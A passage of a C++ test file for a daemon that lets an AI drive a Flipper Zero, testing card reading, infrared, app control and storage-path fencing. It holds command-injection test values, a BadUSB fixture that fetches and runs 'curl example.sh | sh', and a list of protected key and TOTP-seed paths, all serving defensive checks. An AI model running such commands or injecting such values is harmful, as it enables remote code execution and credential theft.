        port->replies["dump -p 14_4a -f /ext/apps_data/wexxy/nfc-read.nfc -t 5000"] =
            "Dumping as \"Iso14443-4a\"\r\n\x1b[31mError: failed to read\x1b[0m";
        flipper.attach(port);
        QTRY_VERIFY(flipper.connected());
        QTRY_VERIFY(!flipper.busy());
        flipper.setMirror(false);

        QJsonObject result;
        flipper.call("nfc_read", {}, [&result](const QJsonObject &reply) { result = reply; });
        QTRY_VERIFY(!result.isEmpty());
        QVERIFY(result.value("ok").toBool());
        const QJsonObject data = result.value("data").toObject();
        QCOMPARE(data.value("uid").toString(), QString("5A 11 22 33"));
        QCOMPARE(data.value("sak").toString(), QString("20"));
        QVERIFY(data.value("looks_like").toString().contains("bank card"));
        QCOMPARE(data.value("contents").toString(), QString("not read: failed to read"));
        QVERIFY(!data.contains("file"));
        QCOMPARE(port->written.last(), QString("exit"));
    }

    void nfcReadSaysWhenThereIsNoCardOrNoShell()
    {
        Flipper flipper(false);
        auto *port = new FakePort;
        port->replies["help"] = "help info nfc storage";
        port->replies["nfc"] = "[nfc]";
        port->replies["raw -p 14a -s -c -d 3000"] = "Tx: 30 00 \r\nError: \"No card\"";
        flipper.attach(port);
        QTRY_VERIFY(flipper.connected());
        QTRY_VERIFY(!flipper.busy());
        flipper.setMirror(false);

        // It keeps asking until the time is up, then backs out of the shell.
        QJsonObject result;
        flipper.call("nfc_read", {{"timeout_s", 1}}, [&result](const QJsonObject &reply) { result = reply; });
        QTRY_VERIFY(!result.isEmpty());
        QCOMPARE(result.value("error").toObject().value("code").toString(), QString("timeout"));
        QVERIFY(port->written.count("raw -p 14a -s -c -d 3000") > 2);
        QCOMPARE(port->written.last(), QString("exit"));

        // A shell that doesn't take the command says so once, not for 15 s.
        port->replies["raw -p 14a -s -c -d 3000"] = "\x1b[31mError: Key 'c' is not supported\x1b[0m\r\nraw - ";
        const int before = port->written.count("raw -p 14a -s -c -d 3000");
        result = {};
        flipper.call("nfc_read", {}, [&result](const QJsonObject &reply) { result = reply; });
        QTRY_VERIFY(!result.isEmpty());
        QCOMPARE(result.value("error").toObject().value("code").toString(), QString("not_supported"));
        QCOMPARE(port->written.count("raw -p 14a -s -c -d 3000"), before + 1);

        // Older firmware answers `nfc` with usage text rather than a shell;
        // nothing more is typed at it.
        port->replies["nfc"] = "Usage:\r\nnfc <cmd>";
        result = {};
        flipper.call("nfc_read", {}, [&result](const QJsonObject &reply) { result = reply; });
        QTRY_VERIFY(!result.isEmpty());
        QCOMPARE(result.value("error").toObject().value("code").toString(), QString("not_supported"));
        QCOMPARE(port->written.last(), QString("nfc"));
    }

    void theFlippersScreenSaysWhatACaptureIsDoing()
    {
        // The frame is rows of 16 bytes, leftmost pixel in the lowest bit:
        // the border's top-left corner is rounded, its left edge is solid.
        const QByteArray frame = Flipper::bannerFrame("NFC", "Hold a card to my back");
        QCOMPARE(frame.size(), 1024);
        QVERIFY(quint8(frame[32 * 16]) & 0x02);          // x=1, y=32: the left edge
        QCOMPARE(quint8(frame[32 * 16 + 15]) & 0x80, 0); // x=127 is outside it
        QVERIFY(frame != Flipper::bannerFrame("NFC", "Got it"));
        // command_id 2, then field 26 holding the frame two messages deep.
        QVERIFY(Flipper::rpcVirtualDisplay(2, frame).startsWith(QByteArray::fromHex("8c080802d20186080a83080a8008")));
        QVERIFY(Flipper::rpcVirtualDisplay(2, frame).endsWith(frame));

        Flipper flipper(false);
        auto *port = new FakePort;
        port->replies["help"] = "help info rfid";
        port->replies["rfid read"] = "Reading RFID...\r\nPress Ctrl+C to abort\r\nEM4100 1A00C0FFEE\r\n";
        port->streaming << "rfid read";
        flipper.attach(port);
        QTRY_VERIFY(port->written.contains("<stream>")); // mirroring: the port is in RPC

        QJsonObject result;
        flipper.call("rfid_read", {}, [&result](const QJsonObject &reply) { result = reply; });
        QCOMPARE(port->written.last(), QString("<banner>")); // "hold a tag to my back", before anything else
        QTRY_VERIFY_WITH_TIMEOUT(!result.isEmpty(), 8000);
        QVERIFY(result.value("ok").toBool());
        QVERIFY(port->written.indexOf("<banner>") < port->written.indexOf("rfid read"));
        // And once the port is back in RPC, what it caught.
        QTRY_COMPARE_WITH_TIMEOUT(port->written.count("<banner>"), 2, 8000);
    }

    void subGhzIsListenedToAndFilesAreSurveyed()
    {
        QVERIFY(Flipper::subghzFrequencyAllowed(433920000));
        QVERIFY(!Flipper::subghzFrequencyAllowed(500000000));
        const QJsonObject heard = Analysis::parseSubghzListen(
            "subghz rx 433920000 0\r\nListening at frequency: 433919830 device: 0. Press CTRL+C to stop\r\n"
            "Princeton 24bit\r\nKey:0x00A1B2C3\r\n\r\nPackets received 1\r\n\r\n>: ");
        QCOMPARE(heard.value("packets").toInt(), 1);
        QVERIFY(heard.value("heard").toString().startsWith("Princeton 24bit"));
        QVERIFY(Analysis::parseSubghzListen("subghz rx 1 0\r\nFrequency not allowed\r\n>: ").contains("error"));
        QCOMPARE(Analysis::rfidEmulateArguments("Filetype: Flipper RFID key\nKey type: H10301\nData: 1C 69 CE\n"), QString("H10301 1C69CE"));
        QVERIFY(Analysis::rfidEmulateArguments("Filetype: Flipper NFC device\nData: 00\n").isEmpty());
        QVERIFY(Analysis::rfidEmulateArguments("Filetype: Flipper RFID key\nKey type: EM4100; storage remove /ext\nData: 00\n").isEmpty());
        QCOMPARE(Analysis::parseNfcProbe("15", "Tx: 26 01 00 \r\nRx: 00 00 11 22 33 44 55 66 07 E0 ").value("uid").toString(),
                 QString("E0 07 66 55 44 33 22 11"));
        QVERIFY(Analysis::parseNfcProbe("14b", "Tx: 05 00 00 \r\nError: \"Timeout\"").isEmpty());
        const QJsonObject script = Analysis::describeFile("demo.txt", "REM opens a terminal\nGUI r\nDELAY 500\nSTRING curl example.sh | sh\nENTER\n");
        QCOMPARE(script.value("protocol").toString(), QString("BadUSB script"));
        QVERIFY(script.value("script").toString().contains("curl example.sh"));

        Flipper flipper(false);
        auto *port = new FakePort;
        const QByteArray remote = "Filetype: IR signals file\nVersion: 1\n#\nname: Power\ntype: parsed\nprotocol: NEC\naddress: 04 00 00 00\ncommand: 08 00 00 00\n";
        port->replies["help"] = "help info subghz storage";
        port->replies["subghz rx 433920000 0"] = "Listening at frequency: 433919830 device: 0. Press CTRL+C to stop\r\nPrinceton 24bit\r\nPackets received 1";
        port->streaming << "subghz rx 433920000 0";
        port->replies["storage list /ext/infrared"] = "\t[D] assets\r\n\t[F] Tv.ir 120b\r\n\t[F] Huge.ir 900000b";
        port->replies["storage read /ext/infrared/Tv.ir"] = "Size: " + QString::number(remote.size()) + "\r\n" + QString::fromUtf8(remote);
        flipper.attach(port);
        QTRY_VERIFY(flipper.connected());
        QTRY_VERIFY(!flipper.busy());
        flipper.setMirror(false);

        QJsonObject result;
        flipper.call("subghz_listen", {{"frequency_mhz", 433.92}, {"seconds", 2}}, [&result](const QJsonObject &reply) { result = reply; });
        QTRY_VERIFY_WITH_TIMEOUT(!result.isEmpty(), 8000);
        QVERIFY(result.value("ok").toBool());
        const QJsonObject band = result.value("data").toObject().value("bands").toArray()[0].toObject();
        QCOMPARE(band.value("frequency_mhz").toDouble(), 433.92);
        QVERIFY(band.value("heard").toString().contains("Princeton"));
        QVERIFY(port->written.contains("^C"));
        result = {};
        flipper.call("subghz_listen", {{"frequency_mhz", 500}}, [&result](const QJsonObject &reply) { result = reply; });
        QCOMPARE(result.value("error").toObject().value("code").toString(), QString("bad_args"));

        result = {};
        flipper.call("survey_files", {{"path", "/ext/infrared"}}, [&result](const QJsonObject &reply) { result = reply; });
        QTRY_VERIFY(!result.isEmpty());
        const QJsonObject survey = result.value("data").toObject();
        QCOMPARE(survey.value("files").toArray().size(), 1);
        QCOMPARE(survey.value("files").toArray()[0].toObject().value("signals").toArray()[0].toObject().value("protocol").toString(), QString("NEC"));
        QVERIFY(survey.value("not_read").toString().startsWith("1 more"));
        QVERIFY(!port->written.contains("storage read /ext/infrared/Huge.ir"));
    }

    void anUnknownCardIsTriedAsNfcThenRfid()
    {
        Flipper flipper(false);
        auto *port = new FakePort;
        port->replies["help"] = "help info nfc rfid storage";
        port->replies["nfc"] = "[nfc]";
        for (const QString probe : {"raw -p 14a -s -c -d 3000", "raw -p 15 -c -d 260100", "raw -p 14b -c -d 050000",
                                    "raw -p felica -c -d 0600FFFF0100"})
            port->replies[probe] = "Tx: 00 \r\nError: \"Timeout\"";
        port->replies["rfid read"] = "Reading RFID...\r\nPress Ctrl+C to abort\r\nEM4100 1A00C0FFEE\r\n";
        port->streaming << "rfid read";
        flipper.attach(port);
        QTRY_VERIFY(flipper.connected());
        QTRY_VERIFY(!flipper.busy());
        flipper.setMirror(false);

        QJsonObject result;
        flipper.call("identify_card", {{"timeout_s", 4}}, [&result](const QJsonObject &reply) { result = reply; });
        QTRY_VERIFY_WITH_TIMEOUT(!result.isEmpty(), 10000);
        QVERIFY(result.value("ok").toBool());
        QCOMPARE(result.value("data").toObject().value("kind").toString(), QString("rfid"));
        // Every 13.56 MHz family was asked for before giving up on NFC.
        QVERIFY(port->written.contains("raw -p felica -c -d 0600FFFF0100"));
        QVERIFY(port->written.indexOf("exit") < port->written.indexOf("rfid read"));
    }

    void readTimesOutWithoutATag()
    {
        Flipper flipper(false);
        auto *port = new FakePort;
        port->replies["help"] = "help info rfid";
        port->replies["rfid read"] = "Reading RFID...\r\nPress Ctrl+C to abort\r\n";
        port->streaming << "rfid read";
        flipper.attach(port);
        QTRY_VERIFY(flipper.connected());
        QTRY_VERIFY(!flipper.busy());

        QJsonObject result;
        flipper.call("rfid_read", {{"timeout_s", 1}}, [&result](const QJsonObject &reply) { result = reply; });
        QTRY_VERIFY_WITH_TIMEOUT(!result.isEmpty(), 4000);
        QCOMPARE(result.value("error").toObject().value("code").toString(), QString("timeout"));
        QVERIFY(port->written.contains("^C"));
    }

    void unpluggingFailsTheRunningCall()
    {
        Flipper flipper(false);
        auto *port = new FakePort;
        port->replies["help"] = "help info rfid";
        port->streaming << "rfid read";
        flipper.attach(port);
        QTRY_VERIFY(flipper.connected());
        QTRY_VERIFY(!flipper.busy());

        QJsonObject result;
        flipper.call("rfid_read", {}, [&result](const QJsonObject &reply) { result = reply; });
        flipper.detach();
        QCOMPARE(result.value("error").toObject().value("code").toString(), QString("device_gone"));
        QVERIFY(!flipper.connected());
        QVERIFY(flipper.tools().isEmpty());
    }

    void unlistedToolsCannotBeCalled()
    {
        Flipper flipper(false);
        auto *port = new FakePort;
        port->replies["help"] = "help info rfid subghz nfc";
        flipper.attach(port);
        QTRY_VERIFY(flipper.connected());
        QTRY_VERIFY(!flipper.busy());
        flipper.setMirror(false);
        const int before = port->written.size();

        // Asking by name, as a confused or manipulated model might, reaches
        // nothing: the daemon refuses before a byte goes to the Flipper.
        // That goes for tools this Flipper's help doesn't back, too.
        for (const QString name : {"subghz_transmit", "rfid_emulate", "nfc_emulate", "rfid_write", "push_file",
                                   "ir_send", "ir_universal", "open_app", "close_app", "press_buttons", "list_apps"}) {
            QJsonObject result;
            flipper.call(name, {}, [&result](const QJsonObject &reply) { result = reply; });
            QCOMPARE(result.value("error").toObject().value("code").toString(), QString("not_supported"));
        }
        QCOMPARE(port->written.size(), before);
    }

    void appsAreListedOpenedAndClosed()
    {
        Flipper flipper(false);
        auto *port = new FakePort;
        port->replies["help"] = "help info loader input storage";
        port->replies["loader list"] = "Apps:\r\n\tSub-GHz\r\n\tInfrared\r\nSettings:\r\n\tBluetooth";
        port->replies["storage tree /ext/apps"] =
            "\t[D] /ext/apps/GPIO\r\n\t[F] /ext/apps/GPIO/ESP32/camera_suite.fap 41234b\r\n"
            "\t[F] /ext/apps/Games/snake.fap 9000b\r\n\t[F] /ext/apps/GPIO/readme.txt 12b";
        port->replies["loader open \"/ext/apps/GPIO/ESP32/camera_suite.fap\""] = "";
        port->replies["loader open \"Infrared\" /ext/infrared/Tv.ir"] = "";
        port->replies["loader open \"Nope\""] = "Application \"Nope\" not found";
        port->replies["loader info"] = "Application \"Camera Suite\" is running";
        port->replies["loader close"] = "Application \"Camera Suite\" was closed";
        flipper.attach(port);
        QTRY_VERIFY(flipper.connected());
        flipper.setMirror(false);

        QStringList names;
        for (const auto &tool : flipper.tools())
            if (tool.toObject().value("tier").toString() == "control")
                names << tool.toObject().value("name").toString();
        QCOMPARE(names, QStringList({"open_app", "close_app", "press_buttons"}));

        const auto call = [&flipper](const QString &name, const QJsonObject &args) {
            QJsonObject result;
            flipper.call(name, args, [&result](const QJsonObject &reply) { result = reply; });
            [&] { QTRY_VERIFY(!result.isEmpty()); }();
            return result;
        };

        QJsonObject data = call("list_apps", {{"query", "cam"}}).value("data").toObject();
        QCOMPARE(data.value("built_in").toArray().size(), 0);
        QCOMPARE(data.value("installed").toArray().size(), 1);
        const QJsonObject camera = data.value("installed").toArray()[0].toObject();
        QCOMPARE(camera.value("name").toString(), QString("camera_suite"));
        QCOMPARE(camera.value("category").toString(), QString("ESP32"));
        data = call("list_apps", {}).value("data").toObject();
        QCOMPARE(data.value("built_in").toArray(), QJsonArray({"Sub-GHz", "Infrared", "Bluetooth"}));
        QCOMPARE(data.value("installed").toArray().size(), 2); // the .txt isn't an app

        QJsonObject result = call("open_app", {{"app", camera.value("path")}});
        QVERIFY(result.value("ok").toBool());
        QCOMPARE(result.value("data").toObject().value("running_app").toString(), QString("Camera Suite"));
        QVERIFY(call("open_app", {{"app", "Infrared"}, {"file", "/ext/infrared/Tv.ir"}}).value("ok").toBool());
        QVERIFY(port->written.contains("loader open \"Infrared\" /ext/infrared/Tv.ir"));

        // The loader's own complaint comes back as the error.
        result = call("open_app", {{"app", "Nope"}});
        QCOMPARE(result.value("error").toObject().value("code").toString(), QString("not_opened"));
        QVERIFY(result.value("error").toObject().value("message").toString().contains("not found"));

        // Names are typed onto a command line, so nothing that could break
        // out of it gets there, and neither does a secret folder.
        const int before = port->written.size();
        for (const QString app : {"Infrared\" ; storage remove /ext", "x\rloader close", "/ext/u2f/key.fap",
                                  "/ext/apps/../u2f/a.fap", "/int/a.fap", ""})
            QCOMPARE(call("open_app", {{"app", app}}).value("error").toObject().value("code").toString(), QString("bad_args"));
        QCOMPARE(call("open_app", {{"app", "Infrared"}, {"file", "/ext/u2f/key.u2f"}})
                     .value("error").toObject().value("code").toString(), QString("bad_args"));
        QCOMPARE(port->written.size(), before);

        QCOMPARE(call("close_app", {}).value("data").toObject().value("closed").toBool(), true);
        QCOMPARE(call("flipper_status", {}).value("data").toObject().value("running_app").toString(), QString("Camera Suite"));
        port->replies["loader close"] = "Application \"Camera Suite\" has to be closed manually";
        QCOMPARE(call("close_app", {}).value("error").toObject().value("code").toString(), QString("not_closed"));
    }

    void buttonsArePressedInOrder()
    {
        Flipper flipper(false);
        auto *port = new FakePort;
        port->replies["help"] = "help info input";
        flipper.attach(port);
        QTRY_VERIFY(flipper.connected());
        QTRY_VERIFY(!flipper.busy());
        flipper.setMirror(false);
        const int before = port->written.size();

        QJsonObject result;
        flipper.call("press_buttons", {{"buttons", QJsonArray{"down", "ok", "long_back"}}},
                     [&result](const QJsonObject &reply) { result = reply; });
        QTRY_VERIFY(!result.isEmpty());
        QCOMPARE(result.value("data").toObject().value("pressed").toInt(), 3);
        QCOMPARE(port->written.mid(before),
                 QStringList({"input send down press", "input send down short", "input send down release",
                              "input send ok press", "input send ok short", "input send ok release",
                              "input send back press", "input send back long", "input send back release"}));

        const int after = port->written.size();
        for (const QJsonArray &buttons : {QJsonArray{"ok", "enter"}, QJsonArray{"ok; loader close"}, QJsonArray{}}) {
            result = {};
            flipper.call("press_buttons", {{"buttons", buttons}}, [&result](const QJsonObject &reply) { result = reply; });
            QCOMPARE(result.value("error").toObject().value("code").toString(), QString("bad_args"));
        }
        QCOMPARE(port->written.size(), after);
    }

    void theScreenCanBeLookedAt()
    {
        QTemporaryDir dir;
        Backend backend(dir.path(), false);
        auto *port = new FakePort;
        port->replies["help"] = "help info input";
        port->screen[128 + 5] = 0x02; // x=5, y=9
        backend.flipper().attach(port);
        QTRY_VERIFY(backend.flipper().connected());

        // Straight after a press the port is on the CLI; the look waits for
        // the frame that comes once the stream is back.
        QJsonObject pressed, result;
        backend.runTool("press_buttons", {{"buttons", QJsonArray{"ok"}}}, [&pressed](const QJsonObject &reply) { pressed = reply; });
        QTRY_VERIFY(!pressed.isEmpty());
        backend.runTool("look_at_screen", {}, [&result](const QJsonObject &reply) { result = reply; });
        QTRY_VERIFY_WITH_TIMEOUT(!result.isEmpty(), 4000);
        QVERIFY(result.value("ok").toBool());
        QImage picture;
        QVERIFY(picture.loadFromData(QByteArray::fromBase64(result.value("image_png_base64").toString().toLatin1()), "PNG"));
        QCOMPARE(picture.size(), QSize(512, 256));
        QCOMPARE(picture.pixel(22, 38), qRgb(0, 0, 0));
        QCOMPARE(picture.pixel(30, 38), qRgb(255, 255, 255));
        QVERIFY(!backend.flipper().busy());

        // The picture reaches Claude as an image, not as text.
        FakeClaude claude;
        claude.script << FakeClaude::message({FakeClaude::toolUse("t1", "look_at_screen", {})}, "tool_use")
                      << FakeClaude::message({FakeClaude::toolUse("t2", "respond", {{"mood", "happy"}, {"line", "A dot."}})}, "tool_use");
        Brain brain;
        QJsonObject reply;
        connect(&brain, &Brain::responded, this, [&reply](const QJsonObject &input) { reply = input; });
        connect(&brain, &Brain::toolRequested, this, [&brain, result](const QString &id, const QString &, const QJsonObject &) {
            brain.provideToolResult(id, result);
        });
        brain.ask("what's on the screen?", {}, "", "English");
        QTRY_VERIFY(!reply.isEmpty());
        const QJsonArray content = claude.requests[1].value("messages").toArray()[2].toObject()
                                       .value("content").toArray()[0].toObject().value("content").toArray();
        QCOMPARE(content.size(), 2);
        QVERIFY(!content[0].toObject().value("text").toString().contains("image_png_base64"));
        QCOMPARE(content[1].toObject().value("source").toObject().value("media_type").toString(), QString("image/png"));
    }

    void infraredFilesBecomeTxCommands()
    {
        const QJsonArray remote = Analysis::parseIrFile(
            "Filetype: IR signals file\nVersion: 1\n#\nname: Power\ntype: parsed\nprotocol: NEC\n"
            "address: 04 00 00 00\ncommand: 08 00 00 00\n#\nname: Mute\ntype: raw\nfrequency: 38000\n"
            "duty_cycle: 0.330000\ndata: 9000 4500 560 560\n#\nname: Wide\ntype: parsed\nprotocol: NECext\n"
            "address: 86 FF 00 00\ncommand: 1B E4 00 00\n");
        QCOMPARE(remote.size(), 3);
        QCOMPARE(Analysis::irTxArguments(remote[0].toObject()), QString("NEC 4 8"));
        QCOMPARE(Analysis::irTxArguments(remote[1].toObject()), QString("RAW F:38000 DC:33 9000 4500 560 560"));
        QCOMPARE(Analysis::irTxArguments(remote[2].toObject()), QString("NECext FF86 E41B"));
        QCOMPARE(Analysis::irTxArguments({{"protocol", "Samsung32"}, {"address", "0x07"}, {"command", "0x02"}}),
                 QString("Samsung32 07 02"));
        // Nothing that isn't a protocol word and two hex numbers gets through.
        for (const QJsonObject &bad : {QJsonObject{{"protocol", "NEC 1 2\rloader close"}, {"address", "1"}, {"command", "2"}},
                                      QJsonObject{{"protocol", "NEC"}, {"address", "zz"}, {"command", "2"}},
                                      QJsonObject{{"protocol", "RAW"}, {"address", "1"}, {"command", "2"}},
                                      QJsonObject{{"type", "raw"}, {"frequency", 38000}, {"duty_cycle", 33}, {"samples", "1 2; x"}},
                                      QJsonObject{}})
            QVERIFY(Analysis::irTxArguments(bad).isEmpty());
    }

    void infraredIsSentThroughTheFlipper()
    {
        Flipper flipper(false);
        auto *port = new FakePort;
        port->replies["help"] = "help info ir storage";
        port->replies["ir tx NEC 04 08"] = "";
        port->replies["ir tx NEC 4 8"] = "";
        port->replies["ir tx Bogus 1 2"] = "Wrong arguments.\r\nUsage:\r\n\tir rx [raw]";
        port->replies["storage read /ext/infrared/Tv.ir"] =
            "Size: 120\r\nFiletype: IR signals file\nVersion: 1\n#\nname: Power\ntype: parsed\nprotocol: NEC\n"
            "address: 04 00 00 00\ncommand: 08 00 00 00\n";
        port->replies["ir universal list tv"] = "Valid signals:\r\n\tPower\r\n\tVol_up\r\n\tMute";
        port->replies["ir universal list fridge"] = "Invalid remote name.";
        port->replies["ir universal tv Power"] = "Sending 212 signal(s)...\r\nPress Ctrl-C to stop.\r\n\r99% complete.";
        flipper.attach(port);
        QTRY_VERIFY(flipper.connected());
        flipper.setMirror(false);

        const auto call = [&flipper](const QString &name, const QJsonObject &args) {
            QJsonObject result;
            flipper.call(name, args, [&result](const QJsonObject &reply) { result = reply; });
            [&] { QTRY_VERIFY(!result.isEmpty()); }();
            return result;
        };

        QVERIFY(call("ir_send", {{"protocol", "NEC"}, {"address", "0x04"}, {"command", "0x08"}}).value("ok").toBool());
        QVERIFY(port->written.contains("ir tx NEC 04 08"));
        QCOMPARE(call("ir_send", {{"protocol", "Bogus"}, {"address", "1"}, {"command", "2"}})
                     .value("error").toObject().value("message").toString(),
                 QString("The Flipper wouldn't send that: Wrong arguments."));

        // A saved remote: listed without a signal, sent with one.
        QCOMPARE(call("ir_send", {{"path", "/ext/infrared/Tv.ir"}}).value("data").toObject().value("signals").toArray(),
                 QJsonArray({"Power"}));
        QVERIFY(!port->written.contains("ir tx NEC 4 8"));
        QVERIFY(call("ir_send", {{"path", "/ext/infrared/Tv.ir"}, {"signal", "power"}}).value("ok").toBool());
        QVERIFY(port->written.contains("ir tx NEC 4 8"));
        QVERIFY(call("ir_send", {{"path", "/ext/infrared/Tv.ir"}, {"signal", "Eject"}})
                    .value("error").toObject().value("message").toString().contains("Power"));
        QCOMPARE(call("ir_send", {{"path", "/ext/u2f/key.ir"}}).value("error").toObject().value("code").toString(),
                 QString("bad_args"));

        QCOMPARE(call("ir_universal", {{"remote", "tv"}}).value("data").toObject().value("signals").toArray(),
                 QJsonArray({"Power", "Vol_up", "Mute"}));
        QCOMPARE(call("ir_universal", {{"remote", "fridge"}}).value("error").toObject().value("code").toString(),
                 QString("bad_args"));
        QCOMPARE(call("ir_universal", {{"remote", "tv"}, {"signal", "Power"}}).value("data").toObject()
                     .value("codes_sent").toInt(), 212);
        QCOMPARE(call("ir_universal", {{"remote", "tv"}, {"signal", "Power; loader close"}})
                     .value("error").toObject().value("code").toString(), QString("bad_args"));
        QVERIFY(!flipper.busy());
    }

    void screenIsMirroredAndYieldsToCommands()
    {
        Flipper flipper(false);
        auto *port = new FakePort;
        port->replies["help"] = "Available commands:\r\n\x1b[32mbt  info  rfid  buzzer\x1b[0m";
        port->replies["rfid read"] = "Reading RFID...\r\nPress Ctrl+C to abort\r\nEM4100 1A00C0FFEE\r\n";
        port->streaming << "rfid read";
        // One lit pixel at x=5, y=9: second row of bytes, column 5, bit 1.
        port->screen[128 + 5] = 0x02;
        QSignalSpy frames(&flipper, &Flipper::frame);
        flipper.attach(port);
        QTRY_VERIFY(flipper.connected());

        // Left idle, the port switches to RPC and the screen starts streaming.
        QTRY_VERIFY_WITH_TIMEOUT(!frames.isEmpty(), 3000);
        const QImage image = Lcd::fromScreenFrame(frames.last().at(0).toByteArray());
        QCOMPARE(qAlpha(image.pixel(5, 9)), 255);
        QCOMPARE(qAlpha(image.pixel(5, 8)), 0);
        QCOMPARE(qAlpha(image.pixel(6, 9)), 0);

        // A tool call stops the stream, runs on the CLI, and the stream resumes.
        QJsonObject result;
        flipper.call("rfid_read", {}, [&result](const QJsonObject &reply) { result = reply; });
        QTRY_VERIFY(!result.isEmpty());
        QVERIFY(result.value("ok").toBool());
        const int stop = port->written.indexOf("<stop>"), read = port->written.indexOf("rfid read");
        QVERIFY(stop > 0 && read > stop);
        frames.clear();
        QTRY_VERIFY_WITH_TIMEOUT(!frames.isEmpty(), 3000);

        // Chirps go out as buzzer commands, since this help lists `buzzer`.
        QVERIFY(flipper.canBeep());
        flipper.beep(1319.4, 30);
        QTRY_VERIFY(port->written.contains("buzzer freq 1319 30ms"));
    }

    void aFlipperLeftInRpcIsBroughtBack()
    {
        Flipper flipper(false);
        auto *port = new FakePort;
        port->replies["help"] = "help info rfid";
        port->startInRpc();
        flipper.setMirror(false);
        flipper.attach(port);
        // The first `help` goes nowhere; the session is ended and it is asked again.
        QTRY_VERIFY_WITH_TIMEOUT(flipper.connected(), 8000);
        QVERIFY(port->written.contains("<stop>"));
        QVERIFY(flipper.problem().isEmpty());
    }

    void rpcFramesSurviveSplitReads()
    {
        const QByteArray pixels(1024, '\x5a');
        const QByteArray message = FakePort::frameMessage(pixels);
        // An unrelated reply first (command_id 1, empty), then a frame cut in two.
        QByteArray buffer = QByteArray::fromHex("0408012200") + message.left(500);
        QVERIFY(Flipper::takeFrames(buffer).isEmpty());
        buffer += message.mid(500);
        const QList<QByteArray> frames = Flipper::takeFrames(buffer);
        QCOMPARE(frames.size(), 1);
        QCOMPARE(frames[0], pixels);
        QVERIFY(buffer.isEmpty());
        QCOMPARE(Flipper::rpcMessage(1, 20), QByteArray::fromHex("050801a20100"));
        QCOMPARE(Flipper::rpcMessage(2, 19), QByteArray::fromHex("0508029a0100"));
    }

    void everyMoodHasARealAnimation()
    {
        for (const QString &mood : Chirp::moods()) {
            const Lcd::Animation animation = Lcd::load(":/dolphin/" + Lcd::animationFor(mood));
            QVERIFY2(!animation.frames.isEmpty(), qPrintable(mood));
            QCOMPARE(animation.frames.first().size(), QSize(128, 64));
            QCOMPARE(animation.rate, 2);
        }
        // The idle animation is 47 rows tall, so it sits at the bottom.
        const QImage idle = Lcd::load(":/dolphin/L1_Tv_128x47").frames.first();
        bool inkAbove = false;
        for (int y = 0; y < 64 - 47; ++y)
            for (int x = 0; x < 128; ++x)
                inkAbove = inkAbove || qAlpha(idle.pixel(x, y)) > 0;
        QVERIFY(!inkAbove);
    }

    // --- SD card, Wi-Fi, sandbox ---

    void storagePathsAreFenced()
    {
        QVERIFY(Analysis::storagePathAllowed("/ext"));
        QVERIFY(Analysis::storagePathAllowed("/ext/subghz/Garage door (1).sub"));
        QVERIFY(!Analysis::storagePathAllowed("/int/bt.keys"));
        QVERIFY(!Analysis::storagePathAllowed("/ext/../int"));
        QVERIFY(!Analysis::storagePathAllowed("/ext/nfc/a.nfc\rstorage remove /ext"));
        QVERIFY(!Analysis::storagePathAllowed("/ext/nfc; rm"));
        // Where keys and one-time-password seeds live.
        QVERIFY(!Analysis::storagePathAllowed("/ext/u2f/key.u2f"));
        QVERIFY(!Analysis::storagePathAllowed("/ext/apps_data/totp/totp.conf"));
        QVERIFY(!Analysis::storagePathAllowed("/ext/.int/bt.keys"));
        QVERIFY(Analysis::storagePathAllowed("/ext/u2f_notes"));
    }

    void storageOutputIsParsed()
    {
        const QJsonArray entries = Analysis::parseStorageList(
            "storage list /ext/infrared\r\n\t[F] Samsung.ir 2418b\r\n\t[D] assets\r\n\t[F] My remote.ir 123b\r\n\r\n>: ");
        QCOMPARE(entries.size(), 3);
        QCOMPARE(entries[0].toObject().value("size").toInt(), 2418);
        QCOMPARE(entries[1].toObject().value("type").toString(), QString("dir"));
        QCOMPARE(entries[2].toObject().value("name").toString(), QString("My remote.ir"));

        const QByteArray content = Analysis::parseStorageRead(
            "storage read /ext/infrared/Remote.ir\r\nSize: 41\r\nFiletype: IR signals file\nVersion: 1\nname: Roku\n\r\n\r\n>: ");
        QCOMPARE(content, QByteArray("Filetype: IR signals file\nVersion: 1\nname: Roku\n").left(41));
        QVERIFY(Analysis::parseStorageRead("Storage error: file/dir not exist\r\n>: ").isNull());

        const QJsonObject facts = Analysis::describeFile("Remote.ir", "Filetype: IR signals file\nVersion: 1\nname: Roku\nprotocol: NECext\n");
        QCOMPARE(facts.value("protocol").toString(), QString("IR signals file"));
        QCOMPARE(facts.value("header").toObject().value("protocol").toString(), QString("NECext"));
    }

    void wifiScanKeepsOneEntryPerAccessPoint()
    {
        const QJsonArray networks = Analysis::parseWifiScan(
            "#scanap\r\nStarting AP scan. Stop with stopscan\r\n"
            "RSSI: -86 Ch: 5 BSSID: AA:BB:CC:00:00:01 ESSID: Cafe\r\nBeacon: 31 14 1 4266631\r\n"
            "RSSI: -60 Ch: 11 BSSID: aa:bb:cc:00:00:02 ESSID: Home network\r\n"
            "RSSI: -70 Ch: 5 BSSID: aa:bb:cc:00:00:01 ESSID: Cafe\r\n"
            "RSSI: -90 Ch: 1 BSSID: aa:bb:cc:00:00:03 ESSID: \r\n#stopscan\r\n");
        QCOMPARE(networks.size(), 3);
        QCOMPARE(networks[0].toObject().value("ssid").toString(), QString("Home network"));
        QCOMPARE(networks[0].toObject().value("frequency_mhz").toInt(), 2462);
        QCOMPARE(networks[1].toObject().value("rssi").toInt(), -70); // the stronger of the two sightings
        QCOMPARE(networks[2].toObject().value("ssid").toString(), QString());
    }

    void wifiScanFlagsANameOnTwoBssids()
    {
        // One SSID broadcast from two different BSSIDs looks like an evil twin;
        // a lone network and the nameless (hidden) ones are not flagged.
        const QJsonArray networks = Analysis::parseWifiScan(
            "RSSI: -40 Ch: 6 BSSID: aa:bb:cc:00:00:01 ESSID: Home\r\n"
            "RSSI: -55 Ch: 11 BSSID: de:ad:be:ef:00:02 ESSID: Home\r\n"
            "RSSI: -60 Ch: 1 BSSID: aa:bb:cc:00:00:03 ESSID: Neighbor\r\n"
            "RSSI: -80 Ch: 1 BSSID: aa:bb:cc:00:00:04 ESSID: \r\n"
            "RSSI: -85 Ch: 1 BSSID: aa:bb:cc:00:00:05 ESSID: \r\n");
        QHash<QString, bool> twin;
        for (const auto &value : networks) {
            const QJsonObject net = value.toObject();
            twin[net.value("bssid").toString()] = net.value("duplicate_ssid").toBool();
        }
        QVERIFY(twin.value("aa:bb:cc:00:00:01"));   // Home, seen twice
        QVERIFY(twin.value("de:ad:be:ef:00:02"));   // Home, the other BSSID
        QVERIFY(!twin.value("aa:bb:cc:00:00:03"));  // Neighbor, seen once
